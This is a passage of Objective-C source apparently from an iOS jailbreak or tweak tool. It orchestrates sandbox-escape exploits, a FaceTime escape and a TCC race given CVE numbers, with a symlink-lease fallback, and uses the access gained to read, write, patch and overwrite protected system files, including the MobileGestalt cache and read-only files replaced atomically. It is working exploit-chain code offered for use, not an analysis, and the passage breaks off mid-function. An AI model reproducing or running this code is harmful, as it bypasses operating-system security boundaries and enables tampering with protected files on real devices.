// mdc_primitive.m — MDC-style file overwrite adapter for the Xen0n escapes.
//
// FaceTime (CVE-2026-132466) and TCC (CVE-2026-132413) are invoked through
// their unchanged DopaminePlus entry points. A confirmed escape is tried
// directly; KAMUI's class-7 symlink lease supplies access when the race does
// not confirm. Every write can back up to Documents/MDCBackups and restore.

#import "mdc_primitive.h"
#import "TerminusCore/PlugTerminus.h"
#import "BQCore.h"
#import "facetime_escape.h"
#import "tcc_race_escape.h"
#import "System/WQHotdog.h"

#import <CommonCrypto/CommonDigest.h>
#import <sys/stat.h>
#import <sys/types.h>
#import <fcntl.h>
#import <unistd.h>
#import <errno.h>
#import <string.h>
#import <stdarg.h>
#import <limits.h>
#import <stdlib.h>
#import <dlfcn.h>

NSString * const MDCErrorDomain = @"MDCErrorDomain";
NSString * const MDCLogNotification = @"MDC27LogNotification";

static NSString * const kMGMobileGestaltCaches =
    @"/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache/Library/Caches";

static const NSUInteger kMDCMaxReadBytes = 64u * 1024u * 1024u;

static MDCStatus *g_status;
static NSRecursiveLock *g_lock;
static NSString *g_lastError;
static NSString *g_lastVia;
static NSString *g_lastOverwrite;
static BOOL g_kamuiInited;
static BOOL g_kamuiReady;
static void (^g_logHandler)(NSString *line);

@implementation MDCStatus
@end

#pragma mark - Init / logging

static void mdc_ensure_init(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        g_lock = [NSRecursiveLock new];
        g_status = [MDCStatus new];
        g_status.active = NO;
        g_status.providerName = @"closed";
        g_status.lastDetail = @"not opened";
        g_lastError = @"";
        g_lastVia = @"";
        g_lastOverwrite = @"";
    });
}

static void mdc_append_log(NSString *line) {
    static dispatch_once_t once;
    static NSString *path;
    dispatch_once(&once, ^{
        NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
        path = [docs stringByAppendingPathComponent:@"escape.log"];
    });
    if (!path.length) return;
    NSData *data = [[line stringByAppendingString:@"\n"] dataUsingEncoding:NSUTF8StringEncoding];
    NSFileManager *fm = [NSFileManager defaultManager];
    if (![fm fileExistsAtPath:path]) {
        [fm createFileAtPath:path contents:data attributes:nil];
        return;
    }
    NSFileHandle *fh = [NSFileHandle fileHandleForUpdatingAtPath:path];
    if (!fh) return;
    @try {
        [fh seekToEndOfFile];
        [fh writeData:data];
        [fh synchronizeFile];
    } @catch (__unused NSException *e) {
    }
    [fh closeFile];
}

static void mdc_log(NSString *fmt, ...) __attribute__((format(NSString, 1, 2)));
static void mdc_log(NSString *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    if (!line) return;
    NSLog(@"[escape] %@", line);
    mdc_append_log(line);
    if (g_logHandler) g_logHandler(line);
    dispatch_async(dispatch_get_main_queue(), ^{
        [[NSNotificationCenter defaultCenter] postNotificationName:MDCLogNotification
                                                            object:nil
                                                          userInfo:@{ @"line": line }];
    });
}

void mdc_set_log_handler(void (^handler)(NSString *line)) {
    mdc_ensure_init();
    [g_lock lock];
    g_logHandler = [handler copy];
    [g_lock unlock];
}

void mdc_respring(void) {
    mdc_log(@"respring requested");
    BQRespring();
}

static void mdc_clear_error_locked(void) {
    g_lastError = @"";
    g_lastVia = @"";
    g_lastOverwrite = @"";
}

static void mdc_set_error_locked(NSString *message) {
    g_lastError = [message copy] ?: @"error";
    mdc_log(@"error: %@", g_lastError);
}

NSString *mdc_last_error(void) {
    mdc_ensure_init();
    [g_lock lock];
    NSString *s = [g_lastError copy] ?: @"";
    [g_lock unlock];
    return s;
}

NSString *mdc_last_via(void) {
    mdc_ensure_init();
    [g_lock lock];
    NSString *s = [g_lastVia copy] ?: @"";
    [g_lock unlock];
    return s;
}

NSString *mdc_last_overwrite(void) {
    mdc_ensure_init();
    [g_lock lock];
    NSString *s = [g_lastOverwrite copy] ?: @"";
    [g_lock unlock];
    return s;
}

MDCStatus *mdc_status(void) {
    mdc_ensure_init();
    [g_lock lock];
    MDCStatus *s = [MDCStatus new];
    s.active = g_status.active;
    s.requestedProvider = g_status.requestedProvider;
    s.providerName = g_status.providerName;
    s.faceTimeTried = g_status.faceTimeTried;
    s.faceTimeEscaped = g_status.faceTimeEscaped;
    s.tccTried = g_status.tccTried;
    s.tccEscaped = g_status.tccEscaped;
    s.kamuiReady = g_status.kamuiReady;
    s.kamuiEscaped = g_status.kamuiEscaped;
    s.lastDetail = g_lastError.length ? g_lastError : g_status.lastDetail;
    [g_lock unlock];
    return s;
}

#pragma mark - Escape modules

static NSString *mdc_string_from_c(const char *s) {
    if (!s) return @"";
    NSString *r = [NSString stringWithUTF8String:s];
    return r ?: @"";
}

// iOS 27 version gates. A patched race is never invoked, even when Auto is
// selected or an old saved provider value asks for it.
static BOOL mdc_os_at_least(NSInteger major, NSInteger minor) {
    NSOperatingSystemVersion os = NSProcessInfo.processInfo.operatingSystemVersion;
    if (os.majorVersion != major) return os.majorVersion > major;
    return os.minorVersion >= minor;
}

static BOOL mdc_facetime_available(void) {
    return !mdc_os_at_least(27, 2);
}

static BOOL mdc_tcc_available(void) {
    return !mdc_os_at_least(27, 1);
}

static BOOL mdc_ensure_kamui_locked(void) {
    if (g_kamuiInited) return g_kamuiReady;
    g_kamuiInited = YES;
    g_kamuiReady = BQCoreInit();
    NSString *gid = BQGroupID() ?: @"(none)";
    NSString *root = BQGroupRoot() ?: @"(none)";
    mdc_log(@"KAMUI init=%d group=%@ root=%@", g_kamuiReady ? 1 : 0, gid, root);
    return g_kamuiReady;
}

static NSDictionary<NSString *, id> *mdc_facetime_dict(facetime_escape_result_t r) {
    return @{
        @"reachable": @(r.service_reachable),
        @"oob": @(r.oob_triggered),
        @"escaped": @(r.escape_ok),
        @"fd": @(r.fd_outside),
        @"detail": mdc_string_from_c(r.detail),
    };
}

static NSDictionary<NSString *, id> *mdc_tcc_dict(tcc_race_escape_result_t r) {
    return @{
        @"reachable": @(r.tcc_reachable),
        @"won": @(r.race_won),
        @"escaped": @(r.escape_ok),
        @"attempts": @(r.attempts),
        @"detail": mdc_string_from_c(r.detail),
    };
}

static NSDictionary<NSString *, id> *mdc_run_facetime_locked(void) {
    facetime_escape_result_t r = facetime_escape_trigger();
    g_status.faceTimeTried = YES;
    g_status.faceTimeEscaped = r.escape_ok;
    g_status.lastDetail = mdc_string_from_c(r.detail);
    mdc_log(@"facetime reachable=%d oob=%d escaped=%d fd=%d · %@",
            r.service_reachable ? 1 : 0, r.oob_triggered ? 1 : 0,
            r.escape_ok ? 1 : 0, r.fd_outside, g_status.lastDetail);
    return mdc_facetime_dict(r);
}

static NSDictionary<NSString *, id> *mdc_run_tcc_locked(void) {
    tcc_race_escape_result_t r = tcc_race_escape_trigger();
    g_status.tccTried = YES;
    g_status.tccEscaped = r.escape_ok;
    g_status.lastDetail = mdc_string_from_c(r.detail);
    mdc_log(@"tcc reachable=%d won=%d escaped=%d attempts=%d · %@",
            r.tcc_reachable ? 1 : 0, r.race_won ? 1 : 0,
            r.escape_ok ? 1 : 0, r.attempts, g_status.lastDetail);
    return mdc_tcc_dict(r);
}

static NSDictionary<NSString *, id> *mdc_run_kamui_locked(void) {
    BOOL init = mdc_ensure_kamui_locked();
    NSString *link = nil;
    int64_t handle = -1;
    BOOL escaped = NO;

    if (init) {
        handle = BQEscape(kMGMobileGestaltCaches, &link);
        if (handle >= 0) {
            escaped = YES;
            BQEndEscape(handle);
        }
    }

    g_status.kamuiReady = init;
    g_status.kamuiEscaped = escaped;
    NSString *detail = [NSString stringWithFormat:@"init=%d handle=%lld escaped=%d link=%@",
                        init ? 1 : 0, (long long)handle, escaped ? 1 : 0, link ?: @"(nil)"];
    g_status.lastDetail = detail;
    mdc_log(@"KAMUI %@", detail);

    return @{
        @"init": @(init),
        @"group": BQGroupID() ?: @"(none)",
        @"root": BQGroupRoot() ?: @"(none)",
        @"handle": @(handle),
        @"escaped": @(escaped),
        @"link": link ?: @"(nil)",
        @"detail": detail,
    };
}

NSDictionary<NSString *, id> *mdc_probe_facetime(void) {
    facetime_escape_result_t r = facetime_escape_probe();
    mdc_log(@"facetime probe reachable=%d · %@", r.service_reachable ? 1 : 0,
            mdc_string_from_c(r.detail));
    return mdc_facetime_dict(r);
}

NSDictionary<NSString *, id> *mdc_run_facetime(void) {
    mdc_ensure_init();
    [g_lock lock];
    NSDictionary *d = mdc_run_facetime_locked();
    [g_lock unlock];
    return d;
}

NSDictionary<NSString *, id> *mdc_probe_tcc(void) {
    tcc_race_escape_result_t r = tcc_race_escape_probe();
    mdc_log(@"tcc probe reachable=%d · %@", r.tcc_reachable ? 1 : 0,
            mdc_string_from_c(r.detail));
    return mdc_tcc_dict(r);
}

NSDictionary<NSString *, id> *mdc_run_tcc(void) {
    mdc_ensure_init();
    [g_lock lock];
    NSDictionary *d = mdc_run_tcc_locked();
    [g_lock unlock];
    return d;
}

NSDictionary<NSString *, id> *mdc_run_kamui(void) {
    mdc_ensure_init();
    [g_lock lock];
    NSDictionary *d = mdc_run_kamui_locked();
    [g_lock unlock];
    return d;
}

BOOL mdc_open(MDCEscapeProvider provider) {
    mdc_ensure_init();
    [g_lock lock];
    @try {
        mdc_clear_error_locked();

        g_status.active = NO;
        g_status.requestedProvider = provider;
        g_status.providerName = @"none";
        g_status.faceTimeTried = NO;
        g_status.faceTimeEscaped = NO;
        g_status.tccTried = NO;
        g_status.tccEscaped = NO;
        g_status.kamuiEscaped = NO;
        g_status.lastDetail = @"opening";

        if (provider == MDCEscapeProviderAuto) {
            if (mdc_facetime_available()) {
                mdc_run_facetime_locked();
            } else {
                g_status.faceTimeTried = YES;
                g_status.faceTimeEscaped = NO;
                mdc_log(@"facetime skipped — patched on iOS %ld.%ld", (long)NSProcessInfo.processInfo.operatingSystemVersion.majorVersion, (long)NSProcessInfo.processInfo.operatingSystemVersion.minorVersion);
            }
            if (!g_status.faceTimeEscaped) {
                if (mdc_tcc_available()) {
                    mdc_run_tcc_locked();
                } else {
                    g_status.tccTried = YES;
                    g_status.tccEscaped = NO;
                    mdc_log(@"tcc skipped — patched on iOS %ld.%ld", (long)NSProcessInfo.processInfo.operatingSystemVersion.majorVersion, (long)NSProcessInfo.processInfo.operatingSystemVersion.minorVersion);
                }
            }
            if (!g_status.faceTimeEscaped && !g_status.tccEscaped) mdc_run_kamui_locked();
        } else if (provider == MDCEscapeProviderFaceTime) {
            if (!mdc_facetime_available()) {
                mdc_set_error_locked(@"FaceTime escape (CVE-2026-132466) is patched on iOS 27.2 and later");
                return NO;
            }
            mdc_run_facetime_locked();
            if (!g_status.faceTimeEscaped) mdc_run_kamui_locked();
        } else if (provider == MDCEscapeProviderTCC) {
            if (!mdc_tcc_available()) {
                mdc_set_error_locked(@"TCC race (CVE-2026-132413) is patched on iOS 27.1 and later");
                return NO;
            }
            mdc_run_tcc_locked();
            if (!g_status.tccEscaped) mdc_run_kamui_locked();
        } else if (provider == MDCEscapeProviderKAMUI) {
            mdc_run_kamui_locked();
        } else {
            mdc_set_error_locked([NSString stringWithFormat:@"unknown escape provider %ld", (long)provider]);
            return NO;
        }

        BOOL active = g_status.faceTimeEscaped || g_status.tccEscaped || g_status.kamuiEscaped;
        g_status.active = active;

        if (g_status.faceTimeEscaped) {
            g_status.providerName = @"facetime";
        } else if (g_status.tccEscaped) {
            g_status.providerName = @"tcc";
        } else if (g_status.kamuiEscaped) {
            g_status.providerName = (provider == MDCEscapeProviderAuto) ? @"kamui" : @"kamui-fallback";
        } else {
            g_status.providerName = @"none";
        }

        if (!active) {
            mdc_set_error_locked(@"no sandbox escape confirmed (FaceTime, TCC and KAMUI all failed)");
            return NO;
        }

        mdc_log(@"escape open OK provider=%@ active=%@", g_status.providerName, g_lastError);
        g_status.lastDetail = [NSString stringWithFormat:@"open via %@", g_status.providerName];
        return YES;
    } @finally {
        [g_lock unlock];
    }
}

void mdc_close(void) {
    mdc_ensure_init();
    [g_lock lock];
    facetime_escape_teardown();
    tcc_race_escape_teardown();
    g_status.active = NO;
    g_status.providerName = @"closed";
    g_status.faceTimeTried = NO;
    g_status.faceTimeEscaped = NO;
    g_status.tccTried = NO;
    g_status.tccEscaped = NO;
    g_status.kamuiEscaped = NO;
    g_status.lastDetail = @"closed";
    mdc_clear_error_locked();
    mdc_log(@"escape close");
    [g_lock unlock];
}

#pragma mark - Access lease

typedef BOOL (^MDCOpBlock)(NSError **error);

static NSError *mdc_posix_error(NSString *what, int code) {
    NSString *msg = [NSString stringWithFormat:@"%@: %s (errno %d)", what, strerror(code), code];
    return [NSError errorWithDomain:NSPOSIXErrorDomain
                               code:code
                           userInfo:@{ NSLocalizedDescriptionKey: msg }];
}

/// Must be called with g_lock held. Tries a confirmed race escape directly,
/// then KAMUI's per-directory sandbox extension, then a direct fallback.
static BOOL mdc_perform_with_access(NSString *path, MDCOpBlock op) {
    if (!g_status.active) {
        if (PlugTerminusHasSandboxAccess()) {
            if (!path.length || ![path isAbsolutePath]) {
                mdc_set_error_locked(@"escape: target must be an absolute path");
                return NO;
            }
            NSError *err = nil;
            if (op(&err)) {
                g_lastVia = @"terminus-sandbox";
                return YES;
            }
            mdc_set_error_locked(err.localizedDescription ?: @"terminus sandbox: operation failed");
            return NO;
        }
        mdc_set_error_locked(@"escape: not open; enable the escape lease first");
        return NO;
    }
    if (!path.length || ![path isAbsolutePath]) {
        mdc_set_error_locked(@"escape: target must be an absolute path");
        return NO;
    }

    NSString *dir = [path stringByDeletingLastPathComponent];
    if (!dir.length) dir = @"/";
    NSError *bestErr = nil;

    if (g_status.faceTimeEscaped || g_status.tccEscaped) {
        NSError *err = nil;
        if (op(&err)) {
            g_lastVia = g_status.faceTimeEscaped ? @"facetime-direct" : @"tcc-direct";
            return YES;
        }
        bestErr = err;
    }

    if (mdc_ensure_kamui_locked()) {
        NSString *link = nil;
        int64_t handle = BQEscape(dir, &link);
        if (handle >= 0) {
            NSError *err = nil;
            BOOL ok = op(&err);
            BQEndEscape(handle);
            if (ok) {
                g_status.kamuiEscaped = YES;
                g_lastVia = @"kamui";
                return YES;
            }
            if (!bestErr || (err && err.code != EACCES && err.code != EPERM)) {
                bestErr = err;
            }
        } else {
            NSError *err = [NSError errorWithDomain:MDCErrorDomain
                                                code:(NSInteger)handle
                                            userInfo:@{ NSLocalizedDescriptionKey:
                                                [NSString stringWithFormat:@"KAMUI BQEscape failed (%lld) for %@",
                                                 (long long)handle, dir] }];
            if (!bestErr) bestErr = err;
        }
    }

    if (!g_status.faceTimeEscaped && !g_status.tccEscaped) {
        NSError *err = nil;
        if (op(&err)) {
            g_lastVia = @"direct";
            return YES;
        }
        if (!bestErr) bestErr = err;
    }

    mdc_set_error_locked(bestErr.localizedDescription ?: @"escape: operation failed");
    return NO;
}

#pragma mark - Raw file I/O

static NSData *mdc_raw_read(NSString *path, NSError **error) {
    int fd = open(path.fileSystemRepresentation, O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        if (error) *error = mdc_posix_error([NSString stringWithFormat:@"open %@", path], errno);
        return nil;
    }

    struct stat st;
    if (fstat(fd, &st) != 0) {
        int e = errno;
        close(fd);
        if (error) *error = mdc_posix_error([NSString stringWithFormat:@"fstat %@", path], e);
        return nil;
    }
    if (S_ISREG(st.st_mode) && st.st_size > (off_t)kMDCMaxReadBytes) {
        close(fd);
        if (error) {
            *error = [NSError errorWithDomain:MDCErrorDomain
                                         code:EFBIG
                                     userInfo:@{ NSLocalizedDescriptionKey:
                                         [NSString stringWithFormat:@"%@ is larger than the 64 MB read cap", path] }];
        }
        return nil;
    }

    NSMutableData *data = [NSMutableData data];
    uint8_t buf[65536];
    for (;;) {
        ssize_t n = read(fd, buf, sizeof(buf));
        if (n < 0) {
            if (errno == EINTR) continue;
            int e = errno;
            close(fd);
            if (error) *error = mdc_posix_error([NSString stringWithFormat:@"read %@", path], e);
            return nil;
        }
        if (n == 0) break;
        if (data.length + (NSUInteger)n > kMDCMaxReadBytes) {
            close(fd);
            if (error) {
                *error = [NSError errorWithDomain:MDCErrorDomain
                                             code:EFBIG
                                         userInfo:@{ NSLocalizedDescriptionKey:
                                             [NSString stringWithFormat:@"%@ exceeds the 64 MB read cap", path] }];
            }
            return nil;
        }
        [data appendBytes:buf length:(NSUInteger)n];
    }
    close(fd);
    return data;
}

static BOOL mdc_raw_write(NSString *path, NSData *data, NSError **error) {
    int fd = open(path.fileSystemRepresentation, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
    if (fd < 0) {
        if (error) *error = mdc_posix_error([NSString stringWithFormat:@"open %@ for write", path], errno);
        return NO;
    }

    struct stat st;
    if (fstat(fd, &st) == 0) {
        mode_t mode = st.st_mode & 07777;
        if (mode) (void)fchmod(fd, mode);
    }

    const uint8_t *bytes = (const uint8_t *)data.bytes;
    NSUInteger left = data.length;
    while (left > 0) {
        ssize_t n = write(fd, bytes, left);
        if (n < 0) {
            if (errno == EINTR) continue;
            int e = errno;
            close(fd);
            if (error) *error = mdc_posix_error([NSString stringWithFormat:@"write %@", path], e);
            return NO;
        }
        bytes += n;
        left -= (NSUInteger)n;
    }
    (void)fsync(fd);
    close(fd);
    return YES;
}

#pragma mark - Backups

static NSString *mdc_backup_directory(void) {
    NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
    NSString *dir = [docs stringByAppendingPathComponent:@"MDCBackups"];
    [[NSFileManager defaultManager] createDirectoryAtPath:dir
                              withIntermediateDirectories:YES
                                               attributes:nil
                                                    error:nil];
    return dir;
}

static NSString *mdc_path_hash(NSString *path) {
    const char *utf8 = path.UTF8String ?: "";
    unsigned char digest[CC_SHA256_DIGEST_LENGTH];
    CC_SHA256(utf8, (CC_LONG)strlen(utf8), digest);
    NSMutableString *hex = [NSMutableString stringWithCapacity:CC_SHA256_DIGEST_LENGTH * 2];
    for (int i = 0; i < CC_SHA256_DIGEST_LENGTH; i++) {
        [hex appendFormat:@"%02x", digest[i]];
    }
    return hex;
}

static NSString *mdc_backup_path_for(NSString *path) {
    return [mdc_backup_directory() stringByAppendingPathComponent:
            [NSString stringWithFormat:@"%@.bak", mdc_path_hash(path)]];
}

static NSString *mdc_backup_meta_for(NSString *path) {
    return [mdc_backup_directory() stringByAppendingPathComponent:
            [NSString stringWithFormat:@"%@.path", mdc_path_hash(path)]];
}

static BOOL mdc_save_backup_raw(NSString *path, NSData *data, NSError **error) {
    if (!data) {
        if (error) {
            *error = [NSError errorWithDomain:MDCErrorDomain
                                         code:EINVAL
                                     userInfo:@{ NSLocalizedDescriptionKey: @"no backup data" }];
        }
        return NO;
    }
    NSString *bak = mdc_backup_path_for(path);
    NSString *meta = mdc_backup_meta_for(path);
    if (![data writeToFile:bak options:NSDataWritingAtomic error:error]) return NO;
    NSData *metaData = [path dataUsingEncoding:NSUTF8StringEncoding];
    if (![metaData writeToFile:meta options:NSDataWritingAtomic error:error]) return NO;
    return YES;
}

static NSData *mdc_load_backup_raw(NSString *path, NSError **error) {
    NSString *bak = mdc_backup_path_for(path);
    if (![[NSFileManager defaultManager] fileExistsAtPath:bak]) {
        if (error) {
            *error = [NSError errorWithDomain:MDCErrorDomain
                                         code:ENOENT
                                     userInfo:@{ NSLocalizedDescriptionKey:
                                         [NSString stringWithFormat:@"no backup for %@", path] }];
        }
        return nil;
    }
    return [NSData dataWithContentsOfFile:bak options:0 error:error];
}

NSString *mdc_backup_path(NSString *path) {
    mdc_ensure_init();
    if (!path.length) return nil;
    [g_lock lock];
    NSString *bak = mdc_backup_path_for(path);
    BOOL exists = [[NSFileManager defaultManager] fileExistsAtPath:bak];
    [g_lock unlock];
    return exists ? bak : nil;
}

BOOL mdc_has_backup(NSString *path) {
    return mdc_backup_path(path) != nil;
}

NSArray<NSString *> *mdc_list_backups(void) {
    mdc_ensure_init();
    [g_lock lock];
    NSString *dir = mdc_backup_directory();
    NSArray<NSString *> *files = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:dir error:nil] ?: @[];
    NSMutableArray<NSString *> *paths = [NSMutableArray array];
    for (NSString *name in files) {
        if (![name.pathExtension isEqualToString:@"path"]) continue;
        NSString *full = [dir stringByAppendingPathComponent:name];
        NSString *original = [NSString stringWithContentsOfFile:full encoding:NSUTF8StringEncoding error:nil];
        if (original.length) [paths addObject:original];
    }
    [g_lock unlock];
    return [paths sortedArrayUsingSelector:@selector(compare:)];
}

#pragma mark - Public file operations

NSData *mdc_read_file(NSString *path) {
    mdc_ensure_init();
    [g_lock lock];
    mdc_clear_error_locked();
    __block NSData *result = nil;
    BOOL ok = mdc_perform_with_access(path, ^BOOL(NSError **error) {
        NSData *data = mdc_raw_read(path, error);
        if (!data) return NO;
        result = data;
        return YES;
    });
    if (ok) {
        mdc_log(@"read %@ (%lu bytes via %@)", path, (unsigned long)result.length, g_lastVia);
    }
    [g_lock unlock];
    return ok ? result : nil;
}

BOOL mdc_write_file(NSString *path, NSData *data, BOOL backupExisting) {
    mdc_ensure_init();
    if (!data) {
        [g_lock lock];
        mdc_set_error_locked(@"mdc_write_file: nil data");
        [g_lock unlock];
        return NO;
    }
    [g_lock lock];
    mdc_clear_error_locked();
    __block BOOL backedUp = NO;
    BOOL ok = mdc_perform_with_access(path, ^BOOL(NSError **error) {
        if (backupExisting) {
            NSError *readErr = nil;
            NSData *old = mdc_raw_read(path, &readErr);
            if (old) {
                NSError *backupErr = nil;
                if (!mdc_save_backup_raw(path, old, &backupErr)) {
                    if (error) *error = backupErr;
                    return NO;
                }
                backedUp = YES;
            } else if (!readErr || readErr.code != ENOENT) {
                if (error) *error = readErr;
                return NO;
            }
        }
        return mdc_raw_write(path, data, error);
    });
    if (ok) {
        mdc_log(@"write %@ (%lu bytes via %@)%s", path, (unsigned long)data.length,
                g_lastVia, backedUp ? " · backup saved" : "");
    }
    [g_lock unlock];
    return ok;
}

BOOL mdc_pull_file(NSString *path, NSString *localPath) {
    if (!localPath.length) {
        [g_lock lock];
        mdc_set_error_locked(@"pull file: empty local path");
        [g_lock unlock];
        return NO;
    }
    NSData *data = mdc_read_file(path);
    if (!data) return NO;

    [g_lock lock];
    NSString *parent = [localPath stringByDeletingLastPathComponent];
    NSError *err = nil;
    if (parent.length && ![[NSFileManager defaultManager] createDirectoryAtPath:parent
                                                   withIntermediateDirectories:YES
                                                                    attributes:nil
                                                                         error:&err]) {
        mdc_set_error_locked(err.localizedDescription ?: @"pull file: cannot create local directory");
        [g_lock unlock];
        return NO;
    }
    BOOL ok = [data writeToFile:localPath options:NSDataWritingAtomic error:&err];
    if (!ok) mdc_set_error_locked(err.localizedDescription ?: @"pull file: local write failed");
    else mdc_log(@"pull %@ -> %@ (%lu bytes)", path, localPath, (unsigned long)data.length);
    [g_lock unlock];
    return ok;
}

BOOL mdc_push_file(NSString *localPath, NSString *targetPath, BOOL backupExisting) {
    if (!localPath.length) {
        [g_lock lock];
        mdc_set_error_locked(@"push file: empty local path");
        [g_lock unlock];
        return NO;
    }
    NSError *err = nil;
    NSData *data = [NSData dataWithContentsOfFile:localPath options:0 error:&err];
    if (!data) {
        [g_lock lock];
        mdc_set_error_locked(err.localizedDescription ?: @"push file: cannot read local file");
        [g_lock unlock];
        return NO;
    }

    // Primary path: MDC-shaped page overwrite (no resize, 0x4000-byte chunks,
    // read-back verification, rollback). Fall back to a resizing write when the
    // replacement is larger than the target or the target does not exist.
    if (mdc_overwrite_file(targetPath, data, backupExisting)) {
        return YES;
    }
    NSString *overwriteError = mdc_last_error();
    mdc_log(@"Page overwrite refused (%@) — falling back to resize write", overwriteError);
    return mdc_write_file(targetPath, data, backupExisting);
}

BOOL mdc_patch_file(NSString *path, uint64_t offset, NSData *bytes) {
    mdc_ensure_init();
    if (!bytes.length) {
        [g_lock lock];
        mdc_set_error_locked(@"patch file: empty patch");
        [g_lock unlock];
        return NO;
    }
    if (offset > kMDCMaxReadBytes || bytes.length > kMDCMaxReadBytes) {
        [g_lock lock];
        mdc_set_error_locked(@"patch file: patch is outside the 64 MB cap");
        [g_lock unlock];
        return NO;
    }

    [g_lock lock];
    mdc_clear_error_locked();
    BOOL ok = mdc_perform_with_access(path, ^BOOL(NSError **error) {
        NSError *readErr = nil;
        NSData *old = mdc_raw_read(path, &readErr);
        if (!old) {
            if (error) *error = readErr;
            return NO;
        }
        NSError *backupErr = nil;
        if (!mdc_save_backup_raw(path, old, &backupErr)) {
            if (error) *error = backupErr;
            return NO;
        }

        NSMutableData *mut = [old mutableCopy];
        NSUInteger start = (NSUInteger)offset;
        if (start > mut.length) [mut increaseLengthBy:start - mut.length];
        NSUInteger end = start + bytes.length;
        if (end < start) {
            if (error) {
                *error = [NSError errorWithDomain:MDCErrorDomain
                                             code:EOVERFLOW
                                         userInfo:@{ NSLocalizedDescriptionKey: @"patch file: offset overflow" }];
            }
            return NO;
        }
        if (end > mut.length) [mut increaseLengthBy:end - mut.length];
        [mut replaceBytesInRange:NSMakeRange(start, bytes.length) withBytes:bytes.bytes];
        return mdc_raw_write(path, mut, error);
    });
    if (ok) {
        mdc_log(@"patch %@ @0x%llx (%lu bytes via %@) · backup saved", path,
                (unsigned long long)offset, (unsigned long)bytes.length, g_lastVia);
    }
    [g_lock unlock];
    return ok;
}

#pragma mark - MDC-shaped page overwrite

static BOOL mdc_pwrite_all(int fd, const uint8_t *bytes, size_t length, off_t offset) {
    while (length > 0) {
        ssize_t n = pwrite(fd, bytes, length, offset);
        if (n < 0) {
            if (errno == EINTR) continue;
            return NO;
        }
        if (n == 0) {
            errno = EIO;
            return NO;
        }
        bytes += n;
        offset += n;
        length -= (size_t)n;
    }
    return YES;
}

static BOOL mdc_pread_exact(int fd, uint8_t *bytes, size_t length, off_t offset) {
    while (length > 0) {
        ssize_t n = pread(fd, bytes, length, offset);
        if (n < 0) {
            if (errno == EINTR) continue;
            return NO;
        }
        if (n == 0) {
            errno = EIO;
            return NO;
        }
        bytes += n;
        offset += n;
        length -= (size_t)n;
    }
    return YES;
}

// Read-only file whose directory is writable: MDC's observable behaviour
// (overwrite an existing file without write permission on the inode) via an
// atomic same-directory replace. The file size is held fixed.
static BOOL mdc_overwrite_by_replace(NSString *path, uint64_t offset, NSData *data,
                                     BOOL backupExisting, NSError **error) {
    NSData *old = mdc_raw_read(path, error);
    if (!old) return NO;

    uint64_t targetSize = (uint64_t)old.length;
    if (offset > targetSize || (uint64_t)data.length > targetSize - offset) {
        if (error) {
            *error = [NSError errorWithDomain:MDCErrorDomain
                                         code:EFBIG
                                     userInfo:@{ NSLocalizedDescriptionKey:
                                         [NSString stringWithFormat:
                                          @"Overwrite cannot grow %@ (file %llu bytes, need offset %llu + %lu)",
                                          path, (unsigned long long)targetSize,
                                          (unsigned long long)offset, (unsigned long)data.length] }];
        }
        return NO;
    }

    if (backupExisting) {
        NSError *backupErr = nil;
        if (!mdc_save_backup_raw(path, old, &backupErr)) {
            if (error) *error = backupErr;
            return NO;
        }
    }

    NSMutableData *full = [old mutableCopy];
    [full replaceBytesInRange:NSMakeRange((NSUInteger)offset, data.length) withBytes:data.bytes];

    struct stat st;
    memset(&st, 0, sizeof(st));
    (void)stat(path.fileSystemRepresentation, &st);

    NSString *dir = [path stringByDeletingLastPathComponent];
    if (!dir.length) dir = @"/";
    static unsigned long long sequence = 0;
    sequence++;
    NSString *tmp = [dir stringByAppendingPathComponent:
                     [NSString stringWithFormat:@".plug_escape.%d.%llu.tmp", getpid(), sequence]];

    int fd = open(tmp.fileSystemRepresentation, O_WRONLY | O_CREAT | O_EXCL | O_CLOEXEC, 0600);
    if (fd < 0) {
        if (error) *error = mdc_posix_error([NSString stringWithFormat:@"create %@", tmp], errno);
        return NO;
    }

    BOOL wrote = mdc_pwrite_all(fd, full.bytes, full.length, 0);
    if (wrote && (st.st_mode & 07777)) (void)fchmod(fd, st.st_mode & 07777);
    if (wrote) (void)fchown(fd, st.st_uid, st.st_gid);
    if (wrote) (void)fsync(fd);
    int writeErrno = errno;
    close(fd);

    if (!wrote) {
        unlink(tmp.fileSystemRepresentation);
        if (error) *error = mdc_posix_error([NSString stringWithFormat:@"write %@", tmp], writeErrno);
        return NO;
    }

    if (rename(tmp.fileSystemRepresentation, path.fileSystemRepresentation) != 0) {
        int e = errno;
        unlink(tmp.fileSystemRepresentation);
        if (error) *error = mdc_posix_error([NSString stringWithFormat:@"rename %@ over %@", tmp, path], e);
        return NO;
    }

    NSError *checkErr = nil;
    NSData *check = mdc_raw_read(path, &checkErr);
    if (!check || check.length < offset + data.length ||
        memcmp((const uint8_t *)check.bytes + (NSUInteger)offset, data.bytes, data.length) != 0) {
        if (error) {
            *error = [NSError errorWithDomain:MDCErrorDomain
                                         code:EIO
                                     userInfo:@{ NSLocalizedDescriptionKey:
                                         [NSString stringWithFormat:@"Replace of %@ failed read-back verification", path] }];
        }
        return NO;
    }

    return YES;
}

BOOL mdc_overwrite_range(NSString *path, uint64_t offset, NSData *data, BOOL backupExisting) {
    mdc_ensure_init();
    if (!data.length) {
        [g_lock lock];
        mdc_set_error_locked(@"overwrite: empty data");
        [g_lock unlock];
        return NO;
    }
    if (offset > (uint64_t)INT64_MAX || data.length > (NSUInteger)INT64_MAX ||
        offset + (uint64_t)data.length < offset ||
        offset + (uint64_t)data.length > (uint64_t)INT64_MAX) {
        [g_lock lock];
        mdc_set_error_locked(@"overwrite: range overflows off_t");
        [g_lock unlock];
        return NO;
    }

    [g_lock lock];
    mdc_clear_error_locked();
    __block NSString *summary = nil;
    const NSUInteger total = data.length;
    const uint8_t *src = (const uint8_t *)data.bytes;

    BOOL ok = mdc_perform_with_access(path, ^BOOL(NSError **error) {
